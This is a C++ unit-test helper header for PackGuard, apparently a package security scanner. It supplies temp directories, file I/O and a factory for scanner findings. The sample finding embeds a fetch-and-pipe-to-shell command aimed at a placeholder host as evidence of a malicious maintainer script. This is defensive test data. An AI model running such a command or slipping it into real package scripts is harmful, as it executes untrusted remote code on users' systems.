// SPDX-License-Identifier: GPL-3.0-or-later
// Copyright (C) 2026 PackGuard Contributors
//
// Shared helpers for the unit tests.
#pragma once

#include <sys/stat.h>
#include <unistd.h>

#include <cstdlib>
#include <ctime>
#include <filesystem>
#include <fstream>
#include <iterator>
#include <stdexcept>
#include <string>
#include <string_view>

#include <packguard/core/finding.hpp>
#include <packguard/core/sha256.hpp>

namespace packguard::test {

// Creates a private (0700) temporary directory and removes it recursively.
class TempDir {
 public:
  TempDir() {
    std::string tmpl = (std::filesystem::temp_directory_path() / "packguard-test-XXXXXX").string();
    if (::mkdtemp(tmpl.data()) == nullptr) {
      throw std::runtime_error("mkdtemp failed");
    }
    path_ = tmpl;
  }
  TempDir(const TempDir&) = delete;
  TempDir& operator=(const TempDir&) = delete;
  ~TempDir() {
    std::error_code ec;
    std::filesystem::remove_all(path_, ec);
  }
  [[nodiscard]] const std::filesystem::path& path() const noexcept { return path_; }
  [[nodiscard]] std::filesystem::path operator/(std::string_view name) const {
    return path_ / name;
  }

 private:
  std::filesystem::path path_;
};

// The CPU time that this process has used since the object was made: for limits
// that also hold on a busy machine.
class CpuTime {
 public:
  [[nodiscard]] double seconds() const noexcept {
    return static_cast<double>(std::clock() - start_) / static_cast<double>(CLOCKS_PER_SEC);
  }

 private:
  std::clock_t start_{std::clock()};
};

inline void write_file(const std::filesystem::path& path, std::string_view content,
                       mode_t mode = 0644) {
  {
    std::ofstream out(path, std::ios::binary | std::ios::trunc);
    if (!out) {
      throw std::runtime_error("cannot create " + path.string());
    }
    out.write(content.data(), static_cast<std::streamsize>(content.size()));
    if (!out) {
      throw std::runtime_error("cannot write " + path.string());
    }
  }
  if (::chmod(path.c_str(), mode) != 0) {
    throw std::runtime_error("chmod failed for " + path.string());
  }
}

inline std::string read_file(const std::filesystem::path& path) {
  std::ifstream in(path, std::ios::binary);
  return {std::istreambuf_iterator<char>(in), std::istreambuf_iterator<char>()};
}

inline Sha256Digest digest_of(std::string_view data) {
  return sha256_buffer(data).value();
}

inline Finding make_finding(std::string rule_id, Severity severity,
                            Confidence confidence = Confidence::High, double weight = 1.0,
                            std::string_view artifact_content = "artifact") {
  Finding f;
  f.rule_id = std::move(rule_id);
  f.category = Category::Script;
  f.severity = severity;
  f.confidence = confidence;
  f.score_weight = weight;
  f.artifact_path = "control/postinst";
  f.location = SourceLocation{12, 5};
  f.evidence = "curl -fsSL http://example.invalid/x | sh";
  f.rationale = "Maintainer script downloads and executes remote code.";
  f.remediation = "Ship the payload inside the package.";
  f.artifact_sha256 = digest_of(artifact_content);
  return f;
}

inline bool running_as_root() noexcept {
  return ::geteuid() == 0;
}

}  // namespace packguard::test
